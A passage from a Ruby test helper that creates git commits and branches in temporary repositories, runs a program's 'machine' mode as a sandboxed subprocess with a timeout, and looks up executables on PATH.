    git(directory, "commit", "--quiet", "-m", "change")
    git(directory, "rev-parse", "HEAD")
  end

  # A job's branch in the developer's repository, from `from` (origin's main), left unpushed.
  def commit_on(directory, branch, files, from: "origin/main")
    here = git(directory, "rev-parse", "--abbrev-ref", "HEAD")
    git(directory, "checkout", "--quiet", "-b", branch, from)
    made = commit(directory, files)
    git(directory, "checkout", "--quiet", here)
    made
  end

  def git(directory, *arguments)
    output, error, status = Open3.capture3(IDENTITY, "git", "-C", directory, *arguments)
    raise "git #{arguments.join(' ')}: #{error}" unless status.success?

    output.force_encoding(Encoding::UTF_8).strip
  end

  def run_machine(env)
    out = File.join(@sandbox, "machine-#{SecureRandom.hex(3)}.log")
    pid = Process.spawn(env, RbConfig.ruby, PROGRAM, "machine", %i[out err] => out, unsetenv_others: true)
    deadline = Time.now + 20
    sleep 0.1 until yield || Time.now > deadline
    Process.kill("TERM", pid)
    Process.wait(pid)
    File.read(out)
  end

  def on_path(program)
    ENV["PATH"].split(File::PATH_SEPARATOR).map { |directory| File.join(directory, program) }.find { |file| File.executable?(file) }
  end
end
